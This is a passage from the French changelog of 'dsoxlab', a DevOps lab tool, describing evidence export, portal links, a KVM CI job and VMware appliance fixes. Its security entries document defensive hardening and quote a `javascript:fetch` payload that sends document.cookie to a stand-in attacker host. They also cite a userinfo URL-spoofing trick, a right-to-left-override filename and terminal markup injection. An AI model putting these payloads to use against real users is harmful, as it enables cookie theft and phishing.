  `setup.yaml` ; et `reset` rejoue le socle, puisque le point de reprise est pris
  avant `setup.yaml`.

  ```yaml
  infra:
    network: lab-k8s
    bootstrap: bootstrap.yaml     # joué une fois, à la fin de provision
  ```

  | Propriété | Comment |
  | --- | --- |
  | joué **une fois** | son contenu est empreint ; tant que l'empreinte tient, `provision` ne le rejoue pas |
  | rejoué quand il **change** | la seule chose utile à faire d'un socle qui a changé. C'est le contenu qui décide, pas la date — un `git clone` réécrit toutes les dates |
  | `provision --bootstrap` | le rejoue sur demande, après un `destroy` partiel |
  | un échec **fait échouer** `provision` | code de sortie **11** : les machines sont debout et ne sont pas utilisables, puisque les labs supposent cette base |
  | déclaré et absent | `validate-structure` le dit, et `provision` refuse de conclure — la même règle qu'une fixture déclarée |

  **Le point de reprise devient le bon, et aucune ligne n'a été écrite pour ça.**
  `run` le prend juste avant `setup.yaml`, donc après le socle : un `reset` de lab
  ramène désormais à un cluster sain plutôt qu'à une machine nue.

  Le marqueur s'écrit **après** le succès, jamais avant — l'invariant que
  l'appliance nous a appris à ses frais. Vérifié avec un vrai Ansible : un socle en
  échec ne laisse rien derrière lui, donc il est rejoué.

  Rien ici ne connaît Kubernetes. Un catalogue dont les labs partagent une base de
  données peuplée, un annuaire ou un registre d'artefacts rencontre le même mur, et
  déclare le même champ.
- **Un job provisionne une vraie VM avec le template `kvm`, puis la détruit**
  (issue #243). `templates/terraform/kvm/` décide si une VM démarre, et aucun job
  ne l'exécutait : « Terraform templates » s'arrête à `validate`, et les cinq
  « Parcours on … » ne provisionnent jamais. Le projet a pourtant une règle pour
  exactement ce cas — **vérifier, ce n'est pas parser** — et la facture a été
  payée avec #234, où un défaut du bloc `os` a été trouvé par un utilisateur, en
  production.

  Le job existe parce que les runners Linux hébergés portent `/dev/kvm` depuis
  avril 2024. Il est prudent parce que ce n'est **pas documenté comme supporté** :
  la page des runners ne mentionne ni KVM ni la virtualisation imbriquée, la
  demande de documentation (actions/runner-images#12933) reste sans réponse, et
  les retours signalent un `/dev/kvm` parfois présent, parfois non.

  Le job ne peut donc mentir dans aucun des deux sens. `/dev/kvm` absent → il le
  **dit** dans le résumé d'exécution et ne conclut rien, sans faire rougir la
  construction pour une indisponibilité qui ne nous appartient pas. `/dev/kvm`
  présent → il provisionne pour de vrai, et tout échec est un échec du produit.
  Il n'est délibérément **pas un contrôle requis**, et il ne se déclenche que sur
  les chemins qui peuvent le casser — tirer une image cloud sur une PR qui touche
  une traduction coûterait sans rien apprendre.

  Ce qu'il éprouve et que rien n'éprouvait : le template sous `apply` et non sous
  `validate`, un domaine qui doit réellement tourner, un hôte qui doit réellement
  répondre, et un `destroy` qui ne doit **rien** laisser derrière lui — le code de
  sortie 6, qu'aucun test ne couvrait non plus.
- **Après `submit`, un lien qui porte le résultat au portail du catalogue**
  (issue #270). Un apprenant ne devrait pas avoir à exporter puis importer à la
  main. Le mécanisme doit rester valable dans WSL, dans VirtualBox, sur une VM
  distante en SSH et sur une instance cloud — où le navigateur n'est en général
  pas sur la même machine et le portail pas joignable depuis là où l'outil
  tourne. Un pont `localhost` ne marche dans aucun de ces cas ; un lien dans tous.

  ```text
  Portail déclaré par ce catalogue :
    formation.example.org

  Rien n'a été envoyé par dsoxlab. Ouvrez ou copiez ce lien pour ajouter le résultat :
  https://formation.example.org/mon-apprentissage/#dsoxlab=eyJzY2hlbWEiOiJkc294…
  ```

  **dsoxlab n'envoie rien, et des tests l'exigent** : pas de `webbrowser.open`,
  pas de `xdg-open`, aucune requête, aucun nom résolu. La preuve voyage dans un
  **fragment**, jamais dans une query string, donc elle n'apparaît dans aucun
  journal de serveur, de reverse proxy ni de CDN — et l'hôte s'affiche sur sa
  propre ligne, parce que ce qu'on lit d'une URL de 600 caractères, c'est son
  début.

  base64url sans remplissage, **aucune compression** : la preuve pèse moins d'un
  kilo-octet (mesuré : 434 caractères de JSON, 579 encodés, pour un plafond de
  32 Ko), et un décompresseur à l'arrivée serait une surface d'attaque pour rien.
  C'est le **même** document Evidence v1 que `export --lab`, avec `count: 1` — un
  seul format, donc qui sait lire le fichier sait lire le lien.

  Deux décisions que l'issue demandait de trancher et de documenter. Le lien
  s'affiche **après une tentative ratée aussi** : une preuve atteste ce qui s'est
  passé, un portail sait en faire une file de révision, et ne montrer que les
  réussites fabriquerait un historique flatteur. Et **sans portail, rien du
  tout** — aucun avertissement, aucune adresse par défaut, parce qu'un catalogue
  sans portail est un cas normal.

  Un portail qui ne passe pas la politique n'affiche **aucun lien**, seulement la
  raison, et renvoie vers `export --out`.
- **Les invariants du projet sont écrits, avec le bug qui a révélé chacun**
  (issue #200). Dix-sept règles étaient appliquées sans avoir jamais été énoncées :
  une sonde qui n'a pas pu regarder ne conclut pas au vert, zéro test n'est pas
  une note de zéro, une adresse n'est pas une machine, un marqueur de travail
  accompli ne s'écrit qu'après le succès, la sortie humaine n'est pas l'interface
  machine. Elles vivaient dans des commentaires, des docstrings de tests et des
  entrées de CHANGELOG — chacune découverte le jour où elle était violée, et
  chacune ayant coûté un bug pour être apprise.

  `docs/design-principles.fr.md` (FR + EN) les énonce en trois familles —
  mesurer, le dire, le contrat — et donne à chacune deux choses : **l'incident**
  qui l'a révélée, parce qu'un principe sans son bug se discute, et **le test qui
  le tient**, parce qu'une règle sans test est une règle qui attend sa régression.
  Là où rien ne garde encore une règle, la page le dit au lieu de le laisser
  croire ; une entrée le dit aujourd'hui.

  Elle écrit aussi ce que le projet **promet** à qui l'intègre — l'héritage de
  #204, fermée : quelles évolutions du contrat sont permises sans casser la v1,
  que le `SCHEMA = 1` de la sortie JSON évolue indépendamment de la version du
  paquet, que les codes de sortie listés ne changent plus de sens, et que les
  alias `kvm`/`incus` de `runtime.type` sont maintenus sans retrait prévu.

  `CONTRIBUTING.fr.md` et le gabarit de PR renvoient à la page plutôt que d'en
  recopier la liste, qui dériverait. Et un test garde la page honnête : chaque
  test qu'elle nomme doit exister, les deux langues doivent nommer les mêmes, et
  aucun invariant ne peut figurer sans son incident.
- **Une preuve pour un seul lab, en fichier ou en copier-coller** (issue #271).
  Le lien vers un portail est la façon la plus directe de remettre un résultat,
  et elle ne suffit pas : un terminal qui ne rend pas les URL cliquables, un
  navigateur sur une autre machine, un environnement isolé, un formateur qui
  collecte à sa manière, un apprenant qui archive la sienne.

  ```bash
  dsoxlab export --lab lvm-extend-persist              # sur stdout
  dsoxlab export --lab lvm-extend-persist -o preuve.json
  ```

  `--lab` rend la **dernière tentative enregistrée** — ce qui s'est passé, pas le
  résultat le plus flatteur — dans le **même** document Evidence v1, avec
  `count: 1`. Un test exige que l'enveloppe soit identique : un second format
  aurait obligé chaque consommateur à en gérer deux pour lire la même chose.
  Mesuré sur une tentative réelle : 434 caractères de JSON compact, 579 encodés
  en base64url, là où le portail accepte 32 Ko.

  Trois situations, trois réponses : un lab inconnu sort en 1 en le nommant, un
  lab jamais tenté sort en 1 avec un message **différent** (un lab inconnu se
  cherche, une preuve absente se gagne), et un lab en `lab_type: validation` ne
  produit rien — il défend un guide et ne note personne.

  `--out` écrit le document dans un fichier et laisse la **sortie standard
  vide**, pour qu'un appelant qui la redirige reçoive du JSON et rien d'autre.
  Rien n'est écrasé sans `--force` — une preuve remplacée en silence est une
  preuve perdue —, un lien symbolique n'est jamais suivi, et l'écriture est
  atomique. Le fichier n'est pas un secret non plus : `0600` convient à un
  `ssh_config` et pas à une preuve qu'un formateur doit pouvoir lire sans
  commencer par un `chmod`.

  Même liste blanche que l'export complet, et les mêmes tests sur ce chemin-ci :
  un second producteur d'un même document est un second endroit par où un champ
  peut fuir.
- **Un catalogue déclare son propre portail de formation** (issue #269). Le
  portail qui consomme les résultats d'un apprenant n'est pas forcément le site
  de l'auteur de dsoxlab : ce peut être celui d'un formateur, une plateforme
  interne, un site statique, un LMS, un portail local — ou aucun. Le moteur ne
  porte donc **aucun domaine de formation**, et l'adresse se déclare là où vit
  le reste de l'identité du catalogue.

  Un bloc racine plutôt qu'un champ de plus sous `repo:`, pour que ce qui viendra
  ensuite — une page de reprise, un format attendu — tienne sans étaler
  `repo.*` :

  ```yaml
  learning:
    portal_url: https://formation.example.org/mon-apprentissage/
  ```

  **Ce que le champ ne dit pas** : que dsoxlab envoie quoi que ce soit — il
  n'envoie rien, jamais —, que le portail est joignable depuis la machine où
  l'outil tourne, que le navigateur y tourne aussi, ou que quiconque l'a
  approuvé. Il est *déclaré par ce catalogue*, et c'est ainsi que la CLI le
  présente. Un catalogue sans ce bloc continue de fonctionner et rien ne
  s'affiche ; deux catalogues peuvent déclarer deux portails différents.

  `https` seulement, par la politique unique de #273 — pas de second parseur, pas
  de seconde liste de schémas. Une exception documentée, pour qui écrit un
  portail : avec `DSOXLAB_PORTAL_LOCAL=1`, une URL en `http` **vers localhost**
  est acceptée, et rien d'autre même la variable posée. Deux gardes plutôt qu'un,
  et une variable d'environnement plutôt qu'un champ du contrat : la machine qui
  joue le lab décide, jamais le catalogue.

  `validate-structure` le dit à l'auteur, avec la raison et sans recopier la
  chaîne fautive. **Rien ne touche au réseau** — aucun nom résolu, aucun HEAD,
  aucun GET : sinon un catalogue ferait frapper la CI de son auteur à l'adresse
  de son choix. Et rien d'autre n'a sa place dans `learning` : pas de jeton, de
  clé d'API, d'en-tête, de webhook ni de commande. Un dépôt versionné n'est pas
  un endroit où poser un secret.
- **`lab_type: validation` — un lab qui défend un guide, et ne note personne**
  (issue #232). Une quatrième forme tournait déjà en production sans avoir de
  nom : une suite d'assertions qui défend les faits publiés par un guide, où un
  test rouge signale un guide à rafraîchir et non un apprenant en faute. Un
  catalogue le dit exactement ainsi dans son propre en-tête, deux lignes avant
  de déclarer `category: validation` parce qu'il fallait bien déclarer quelque
  chose.

  dsoxlab leur appliquait pourtant tout l'appareil pédagogique : une note dans
  la base, une place dans la progression, des indices facturés contre un score.
  Rien de tout cela ne veut dire quoi que ce soit quand le rouge accuse un
  **guide**.

  | Quoi | Sur un lab `validation` |
  | --- | --- |
  | `check` | **inchangé** — jouer les tests est tout l'objet du lab |
  | la note | **rien** n'est écrit dans `<catalogue>/.dsoxlab.db` |
  | `scores`, `progress`, `next` | l'ignorent ; `next` ne le propose jamais |
  | `hint` | dit qu'il n'y a rien à trouver |
  | `validate-structure` | cesse d'exiger que le barème tombe juste |
  | `run` | **inchangé** — la machine et le répertoire de travail restent nécessaires |

  Étendre l'énuméré existant plutôt qu'ajouter un champ, et le porter sur le
  **lab** plutôt que sur le dépôt : un catalogue peut porter une stack
  d'infrastructure et, à côté, deux suites d'assertions — un indicateur au
  niveau du dépôt forcerait une réponse unique pour l'ensemble. Les trois
  catalogues publiés ne déclarent la valeur nulle part : aucun ne change de
  comportement.
- **`prerequisites` : ce qu'un capstone suppose, et que `doc_url` ne sait pas
  dire** (issue #222). Un lab porte un seul `doc_url` — la leçon qu'il éprouve
  — et c'est exactement ce qu'il faut pour un micro-lab. Un capstone croise
  plusieurs sujets et ne peut en nommer qu'un : le champ est honnêtement
  renseigné et sous-annonce quand même ce que le lab couvre. Un lecteur conclut
  que le capstone CKA porte sur le dépannage, alors qu'il exige aussi de
  corriger une réserve CPU, d'apparier un volume et d'exposer un Service.

  ```yaml
  lab_type: capstone
  prerequisites:
    - cka-node-affinity
    - cka-pv-pvc-storageclass
  ```

  Une liste de `doc_url` multiples répondrait à moitié : elle dirait « ce lab
  éprouve ces sept leçons », ce qui est vrai et peu utile. Les prérequis disent
  l'**ordre**, qui est la vraie information.

  `validate-structure` vérifie que chaque identifiant nomme un lab du même
  catalogue, et signale un lab qui se nomme lui-même. Ce contrôle est tout
  l'intérêt : un prérequis qui pointe dans le vide ne casse aucun test et
  n'empêche aucun run — il affiche un ordre qui ne mène nulle part, c'est-à-dire
  le genre d'erreur qu'un auteur ne découvre jamais. Le champ est aussi exposé
  dans `--json` : un champ que personne ne peut lire ne sert à personne.

- **`dsoxlab export` : tous les résultats en un document, sans rien à deviner**
  (issue #265). Le site affichera ce qu'un apprenant a pratiqué et prouvé, sans
  compte ni serveur : les résultats s'exportent depuis sa machine et s'importent
  dans son navigateur. Il faut pour cela un document que dsoxlab produit et que
  le site lit sans rien déduire.

  `scores --json` était une bonne base et laissait deviner quatre choses. **Le
  verdict n'était pas explicite** — une tentative mesurée mais ratée est
  inscrite elle aussi, et la colonne s'appelle pourtant `validated_at`, si bien
  que le consommateur devait déduire la validation de
  `passed_tests == total_tests`, règle écrite nulle part. **Le catalogue n'était
  pas nommé**, alors que les identifiants ne sont distincts d'un catalogue à
  l'autre que par chance. **`lab_type` manquait**, alors qu'il décide si une
  ligne se lit comme une pratique ou comme une preuve. Et **l'export était
  tronqué** à vingt lignes par défaut, cinquante par la base, sans le dire.

  `export` est une commande à part plutôt qu'une option de `scores`, parce que
  `scores` est un affichage et que ceci est un document. C'est le **contrat Evidence v1** :
  `"schema": "dsoxlab-evidence-v1"` — un nom, pas un numéro, parce que ce
  document quitte dsoxlab et que `{"schema": 1}` ne dit pas de quoi il est le
  schéma 1. Il porte le producteur et sa version, l'identifiant et la révision
  du catalogue, et une ligne par résultat avec `catalog`, `lab_type`, un
  `validated` explicite, le verdict d'examen quand il y en a un, et
  `attempted_at` — un nom qui ne préjuge plus du résultat.

  **Le catalogue est une entrée non fiable** — `dsoxlab catalog add <url>`
  clone un dépôt git arbitraire — et ce document quitte la machine. Il est donc
  construit par **allowlist positive**, jamais en sérialisant un objet interne
  dont on retirerait des clés, et cinq tests négatifs tiennent ce qui ne doit
  jamais y apparaître : chemins absolus, `$HOME`, hostname, nom d'utilisateur,
  variables d'environnement, sortie pytest brute, provider, cible, inventaire,
  SSH. `catalog.path` figurait dans le premier jet et en a été retiré pour
  cette raison même — un chemin publie un nom d'utilisateur, parfois un nom de
  famille.

  **Les identifiants du catalogue sont contrôlés avant de sortir.**
  `catalog.id` vient du catalogue, et retombe sur le nom du répertoire quand le
  `meta.yml` est illisible — un nom de dossier étant libre. Les deux traversent
  la même frontière de confiance, donc les deux sont validés : de 1 à 128
  caractères, sans caractère de contrôle, sans surcharge de direction, sans
  caractère de largeur nulle. Un `catalogue\u202egnp.exe` se lit
  `catalogueexe.png` dans un terminal alors que la donnée dit autre chose, et
  le portail destinataire refuse de toute façon ces identifiants. L'export
  **refuse** plutôt qu'il n'assainit : nettoyer un identifiant romprait le
  rattachement entre une preuve et le lab qu'elle atteste.

  **Aucun domaine, site ou URL n'y figure**, et un test l'affirme : dsoxlab
  produit une preuve, il ne décide pas qui la consomme. C'est ce qui permet à
  un formateur autre que l'auteur du catalogue de s'en servir, et ce sur quoi
  s'appuieront les issues du lien de remise et de la preuve unitaire. Les labs de
  `lab_type: validation` en sont exclus : ils ne notent personne.

  Mesuré sur un vrai catalogue : **179 lignes exportées sur 179 en base**, là
  où `scores` en aurait montré vingt.
- **Une seule politique d'URL pour tout ce qu'un catalogue déclare** (issue
  #273). Un catalogue est une entrée non fiable — `dsoxlab catalog add <url>`
  clone un dépôt git arbitraire — et ses URL étaient traitées comme du contenu.
  Reproduit avant d'être corrigé, sur un lab déclarant
  `doc_url: "javascript:fetch('https://attaquant.test/'+document.cookie)"` :
  `dsoxlab guide --print` rendait la valeur telle quelle, paramètres de campagne
  greffés, et sans `--print` elle atteignait `webbrowser.open()`.

  `validate-structure` contrôle bien ce champ. Il n'est pas une barrière de
  sécurité : il n'est ni automatique, ni exigé avant d'utiliser un catalogue. Le
  contrôle est désormais rejoué **au point d'usage**, par une primitive unique
  (`src/dsoxlab/security/urls.py`) qui analyse réellement l'URL, exige un hôte,
  refuse `utilisateur:motdepasse@`, refuse les caractères de contrôle, et refuse
  tout schéma hors de sa politique — `javascript:`, `data:`, `file:`, `ftp:`,
  `ssh:`, et tout gestionnaire de protocole installé sur la machine.

  Deux politiques, déclarées plutôt que réimplémentées : les URL de
  documentation et d'issues acceptent `http` et `https`, un portail de preuves
  n'acceptera que `https`. Un seul analyseur, pour que la plus permissive ne
  devienne pas la règle en silence. `doc_url`, `repo.issues_url` et l'URL
  dérivée du remote git d'un catalogue y passent toutes, et #269/#270 la
  réutiliseront au lieu d'écrire un troisième contrôle.

  **Aucune sonde réseau.** Rien ne résout de nom, n'ouvre de connexion et ne
  suit de redirection pour décider si une URL est acceptable — sinon un
  catalogue déclarant `doc_url: http://192.168.1.1/admin` ferait émettre cette
  requête depuis votre poste, ou depuis le runner de CI.
  `validate-structure --check-urls` reste ce qu'il était : un contrôle réseau
  volontaire et explicite.

  Le modèle est écrit une seule fois, dans
  [docs/security.fr.md](./docs/security.fr.md), y compris ce dont il ne protège
  **pas** — les playbooks et les tests d'un lab tournent avec vos privilèges, et
  aucune validation d'URL n'y change rien.

### Modifié

- **`dsoxlab guide` n'ouvre plus le navigateur de lui-même** (issue #273). Une
  URL syntaxiquement sûre n'est pas une destination approuvée : l'adresse vient
  du catalogue, et la décision d'y aller revient au lecteur. La commande affiche
  l'URL, et `--open` l'ouvre. `--print` continue de marcher et vaut désormais le
  défaut, raison pour laquelle il reste : les scripts s'en servent.

  `support --issue` demandait déjà avant d'ouvrir, et continue, avec une
  destination validée par la même politique.

### Corrigé

- **VMware refusait l'appliance : l'empreinte du manifeste n'était pas celle que
  son lecteur calcule** (issue #279). Remonté par un utilisateur, et confirmé à
  l'octet près sur l'image 0.2.5 publiée.

  Un VMDK `streamOptimized` est un **flux** : son lecteur suit une chaîne de
  marqueurs de 512 octets et s'arrête au marqueur de fin — `val=0, size=0,
  type=0`, un secteur entièrement nul. `qemu-img` n'écrit pas un flux conforme :
  il laisse `gdOffset` à un offset réel au lieu de `0xFFFFFFFFFFFFFFFF`, n'écrit
  ni footer ni marqueur de fin, et termine le fichier par une zone de zéros. Le
  lecteur prend le premier secteur de cette zone pour la fin du flux.

  ```text
  taille du disque             : 436 160 000 octets
  dernier octet utile          : 436 094 621
  secteur nul suivant          : 436 094 976
  octets après ce secteur      : 64 512   ← jamais lus par ovftool, comptés par nous
  ```

  Le disque était intact : seules les deux lectures divergeaient. La fabrique
  **coupe désormais le fichier juste après ce marqueur** — vérifié sur l'image
  publiée : `qemu-img check` reste propre et les 20 Gio relus sont identiques
  octet pour octet — et surtout elle **refuse de livrer une image** dont
  l'empreinte du fichier n'est pas aussi celle de son flux. C'est ce contrôle qui
  empêche le défaut de repartir, parce qu'il mesure le résultat et non
  l'intention.

  Pourquoi aucun contrôle local ne l'avait vu : l'OVA était vérifiée par `tar`,
  `xmllint` et `sha256sum`, trois outils qui lisent un *fichier*, et importée
  sous VirtualBox, qui ne vérifie pas le manifeste. Le destinataire, lui, lit un
  *flux*.

  Pour les images déjà publiées (≤ 0.2.5) : `ovftool --skipManifestCheck`, ou le
  `.qcow2` sous KVM, ou VirtualBox.
- **VMware ramenait l'appliance à « Other (32-bit) »** (issue #279).
  `ovf:id="96"` est la bonne valeur CIM (« Debian 64-Bit »), mais l'OVF ne
  déclarait ni `vmw:osType` ni `<Description>` : VMware ne trouve alors aucun nom
  d'OS — d'où l'identifiant vide dans son message — et retombe sur un profil
  **32 bits** pour un invité qui n'existe qu'en 64 bits. Les deux sont désormais
  déclarés, et l'OVF valide toujours le schéma DMTF.
- **Un caractère dans un catalogue rendait tout le catalogue inaffichable**
  (issue #273). Mesuré avant le correctif, sur un lab déclarant
  `title: "Titre [red]hostile[/red] et [/] non apparié"` :

  ```text
  $ dsoxlab list-labs
  MarkupError: closing tag '[/]' at position 28 has nothing to close
  $ dsoxlab show casse
  MarkupError: closing tag '[/]' at position 113 has nothing to close
  ```

  Les deux commandes sortaient en trace Python. Les valeurs du contrat étaient
  interpolées dans du balisage Rich, si bien qu'un catalogue pouvait aussi
  colorer ce qu'il voulait, poser un hyperlien `[link=…]` où il voulait — la
  cible de l'un n'est pas ce que l'œil lit — ou renommer la fenêtre du terminal
  avec une séquence `OSC`.

  Les valeurs du contrat sont maintenant échappées là où elles sont rendues, les
  caractères de contrôle et les surcharges de direction sont remplacés, et
  `show` affiche l'adresse du guide en texte brut au lieu d'un lien cliquable.
  La console porte en plus un filet : un balisage qu'elle ne sait pas analyser
  est rendu littéralement au lieu de lever. Les deux comptent — le filet couvre
  les points d'affichage que personne n'a encore pensé à protéger, ce qui est
  précisément là que se trouvera le prochain défaut.

  Trouvé ainsi, après le premier correctif : le titre de section du `meta.yml`,
  affiché par `progress`, était encore interprété.
- **`repo.issues_url` était contrôlée par préfixe** (issue #273). Un
  `startswith(("http://", "https://"))` aurait accepté
  `https://vrai-site.test@attaquant.test/issues`, où l'œil lit le premier nom et
  le navigateur va au second. Le champ passe désormais par la politique d'URL,
  et une valeur refusée retombe sur le remote git comme avant — un rapport de
  diagnostic ne se perd pas parce qu'un catalogue a mal déclaré où l'envoyer.
- **Une coupure de réseau était rendue comme un défaut de lab, et la même URL
  était demandée une fois par lab** (issue #224). `validate-structure
  --check-urls` a fait passer une CI verte au rouge sur quatre guides déclarés
  injoignables ; les quatre rendaient 200 depuis un poste, et une simple
  relance du même commit est passée au vert. Rien n'avait bougé dans ces labs.

  Trois choses n'allaient pas, et c'est la troisième qui compte.

  **Il ne réessayait jamais.** Un « Connection reset by peer » sur une URL qui
  répondait la minute d'avant est un incident, pas une page morte. Le contrôle
  tente désormais trois fois, avec une courte attente croissante — et seulement
  sur une erreur réseau : un 404 ne devient pas un 200 parce qu'on insiste,
  donc un statut HTTP n'est jamais réessayé.

  **Il posait 58 fois la même question pour 35 réponses.** Plusieurs labs
  jumellent la même leçon, et c'est voulu : une compétence par lab, un guide
  qui en couvre plusieurs. Une page était demandée quatre fois dans la même
  seconde, et le catalogue venait de passer de 53 à 58 labs le jour où le
  contrôle a commencé à échouer. Les URL sont maintenant dédupliquées avant
  d'être interrogées, et chaque verdict est rattaché à tous les labs concernés.

  **Et il confondait deux verdicts.** Un guide qui rend 404 est un défaut du
  lab : il fait échouer la commande. Un guide auquel le réseau n'a jamais
  répondu n'est ni un défaut ni un succès : c'est un contrôle qui n'a pas pu
  regarder. Il est désormais rapporté à part, dans sa propre section et dans un
  champ `doc_urls_unreachable` du document JSON, et il **ne fait plus échouer
  la commande**. Un rouge auquel personne ne croit apprend à relancer sans
  lire, et c'est ainsi qu'un vrai 404 finit par passer.


## [0.2.5] - 2026-09-26

### Corrigé

- **`/dev/kvm` existait et ne pouvait pas s'ouvrir.** Le nœud est bien là sur
  un runner GitHub — le job le contrôle en premier, et `kvm-ok` le confirme —
  mais il appartient au groupe `kvm`, où le compte `runner` n'est pas. QEMU
  échoue alors sur *Qemu failed to start*, un message qui ne nomme ni le
  fichier ni le droit, et Packer s'arrête au bout de vingt-trois secondes. Une
  règle udev rend désormais le nœud accessible, et le job **l'ouvre** au lieu
  de supposer que la règle a pris : un contrôle qui n'a pas pu regarder ne
  conclut jamais au vert.

- **Le build ne tait plus son propre échec.** `PACKER_LOG=1` écrit maintenant
  dans un fichier, dont les deux cents dernières lignes ne sont affichées
  **qu'en cas d'échec**. Le journal détaillé est illisible quand tout va bien
  et indispensable quand QEMU ne dit rien d'utile — c'est-à-dire exactement la
  situation qui a coûté cette version.

## [0.2.4] - 2026-09-26

### Corrigé

- **Le build de l'appliance a avancé d'une étape, et s'est arrêté sur la
  précédente.** `/mnt` étant enfin accessible en écriture, c'est Packer qui a
  refusé de démarrer : *Output directory '/mnt/appliance/out' already exists.
  It must not exist.* Ce refus est une qualité — c'est ainsi que Packer
  garantit qu'il n'écrase jamais un build précédent — et l'étape de
  préparation créait précisément ce répertoire. Elle ne crée plus que le
  parent et le répertoire temporaire, et laisse `out/` à Packer. Deux échecs
  de suite au même endroit disent quelque chose qu'il vaut la peine de
  retenir : un workflow qui n'a jamais tourné est un workflow qui ne marche
  pas, et le seul moyen de le savoir est de le jouer.

## [0.2.3] - 2026-09-26

### Corrigé

- **Le workflow de l'appliance n'avait jamais tourné, et il est mort au bout de
  quatre centièmes de seconde.** `mkdir: cannot create directory
  '/mnt/appliance': Permission denied` — sur un runner GitHub, `/mnt`
  appartient à root, et c'est là qu'est la place (environ 70 Go contre 14 sur
  `/`). Aucun build local ne pouvait le montrer : sur une machine de
  développement, ce répertoire existe et s'écrit. Une étape dédiée le crée
  désormais en `sudo` et le remet au runner.

- **L'image est publiée à chaque release, et plus seulement aux mineures.**
  L'ancienne règle économisait de la bande passante et coûtait plus qu'elle
  n'économisait : la documentation annonçait une appliance que la dernière
  release ne portait pas, et le lecteur devait deviner laquelle des
  précédentes l'avait. « La dernière release porte l'image » est la seule
  phrase qui n'appelle aucune nuance, et rien ne s'accumule puisque l'étape de
  rétention garde les deux derniers jeux. Les deux workflows partant désormais
  du même tag, l'upload attend que la Release existe au lieu de le supposer —
  et dit quel workflow regarder si elle n'arrive jamais.

### Modifié

- **La documentation est un parcours, plus une pile de pages.** Relue de bout
  en bout contre le code, elle portait des ruptures qu'aucune page seule ne
  pouvait révéler :

  `learner.fr.md` promettait `run` juste après le clonage d'un catalogue, alors
  que **66 des 86 labs du catalogue Linux** sont des labs `vm` : ce `run` sort
  en 2, le `provision` qu'il suggère sort en 1 faute de clé SSH, et ni
  `instructor bootstrap`, ni `start`, ni le mot Terraform n'apparaissaient sur
  la page. Elle nomme maintenant ce qu'un lab `vm` demande à une machine, et
  met `start` en premier — la commande qui joue tout l'ordre en annonçant
  chaque étape avec la commande qui la rejoue seule.

  `catalog-author.fr.md` listait les fichiers d'un lab sans dire ce qu'on y
  met. Le barème que `validate-structure` impose (`### … (20 pts)` face à un
  en-tête `N tâches, M points`, et un point par test), le format de
  `hints.yaml`, et l'emplacement de `conftest.py` — pytest s'exécute depuis la
  racine du catalogue — n'étaient documentés nulle part.

  Le README n'atteignait ni l'index, ni `exit-codes.fr.md`,
  `machine-output.fr.md` et `infra-only.fr.md` : trois pages de référence
  inaccessibles depuis la porte d'entrée.

  La clé SSH était décrite comme quelque chose que le catalogue livre. Il ne la
  livre pas : les catalogues publiés ignorent tout le répertoire `ssh/`, et
  `provision` refuse de démarrer sans la moitié privée. Elle se génère **par
  clone**, avec `instructor bootstrap`, apprenants compris.

  `contract-v1.fr.md` se contredisait à neuf lignes d'intervalle sur le
  caractère obligatoire de `repo.category`.

- **`docs/appliance.fr.md` est un pas-à-pas**, de l'installation de VirtualBox
  au premier lab, avec la vérification d'empreinte, la mémoire à donner à la
  machine selon celle de l'hôte, ce que montre le premier démarrage en trois
  temps, et un tableau de dépannage. Les deux README ouvrent sur les deux
  façons d'entrer, chacune avec son parcours en quatre étapes.

### Ajouté

- **Rendre à César** : l'appliance est l'idée de [@cedric-ribier], et elle
  existe parce qu'il en avait déjà construit une de bout en bout, documentée
  dans [#91](https://github.com/stephrobert/dsoxlab/issues/91). Celle qui est
  livrée ici s'en inspire directement.

[@cedric-ribier]: https://github.com/cedric-ribier

## [0.2.2] - 2026-09-26

### Ajouté

- **L'appliance : une VM prête à jouer, construite par la CI** (issue #91,
  déplacée au jalon 0.3.0 et désormais entamée). Pour Windows et macOS, où
  `uv tool install dsoxlab` n'est pas une option. Sur Linux elle reste la mauvaise
  réponse, et le README le dit : télécharger un demi-gigaoctet pour éviter une
  commande n'a aucun sens.

  `packer/` porte la recette (builder `qemu`, installation Debian 13 automatisée,
  quatre scripts de provisioning) et `.github/workflows/appliance.yml` la construit
  **sur un runner GitHub-hosted**, sans machine à nous : les runners Linux exposent
  `/dev/kvm`, donc QEMU y est accéléré. Ce choix retire du même coup `ovftool`
  (propriétaire) et VirtualBox de la chaîne : l'OVA est dérivée du qcow2 avec
  `qemu-img` et `tar` seulement.

  L'image **n'épingle rien**. Le premier démarrage installe le dernier dsoxlab, et
  les hyperviseurs seulement si l'hôte expose la virtualisation imbriquée, vérifiée
  en direct et jamais supposée. Elle est reconstruite à **chaque version
  publiée**, correctifs compris : la dernière release porte l'image, et c'est la
  seule phrase qui n'appelle aucune nuance. Rien ne s'accumule pour autant —
  seuls les deux derniers jeux sont conservés.

  Mesuré, non estimé : **461 Mio** pour le qcow2 et **446 Mio** pour l'OVA,
  construits en 4 min 50 s, contre un budget que le workflow impose à 800 Mio. Une
  appliance comparable construite avec `virtualbox-iso` pèse 979 Mio.

- **Le README présente désormais les deux façons d'entrer**, côte à côte :
  installer l'outil, ou télécharger l'appliance. Il dit aussi laquelle est la
  bonne sous Linux, plutôt que de les vendre à égalité.

- **Seuls les deux derniers jeux d'images sont conservés sur les Releases.**
  Environ 900 Mo par version, pour toujours, pour des images qui
  n'épinglent aucune version de dsoxlab et installent la dernière au premier
  démarrage : une ancienne n'offre aucune reproductibilité, seulement son
  poids. Deux plutôt qu'une, pour qu'une image cassée ait un recours. Les
  Releases, leur changelog et les distributions Python ne sont pas touchés.

- **L'OVA est proposée pour VMware autant que pour VirtualBox**, et le workflow
  tient maintenant cette promesse : l'OVF est validé contre le schéma DMTF à
  chaque build. VirtualBox importe à peu près n'importe quoi, VMware contrôle —
  et sans licence Broadcom, la conformité à la spécification est la seule façon
  honnête de tenir l'affirmation. La page de l'appliance dit franchement ce qui
  a été éprouvé et ce qui ne l'a pas été, et qu'**Apple Silicon est hors de
  portée** : les deux images sont x86-64, les runners arm64 de GitHub n'exposent
  aucun `/dev/kvm` pour en construire une autre, et la virtualisation imbriquée
  sur ces Mac n'existe qu'à partir du M3.

### Corrigé

- **Trois défauts de cette recette, chacun attrapé par une mesure et non par une
  relecture.** Ils valent d'être consignés parce qu'ils sont du genre qui se livre
  en silence :

  `fstrim` **rend un succès sans rien libérer** quand le disque de build est
  attaché en `discard=ignore`, qui est le défaut de Packer. L'invité annonçait
  « 520.4 MiB trimmed » pendant que le qcow2 gardait tout : 1110 Mio d'artefact
  contre 597 pour le témoin. Le disque est donc attaché en `unmap`, avec
  `detect_zeroes=unmap` pour que la mise à zéro ne coûte rien, et le repli
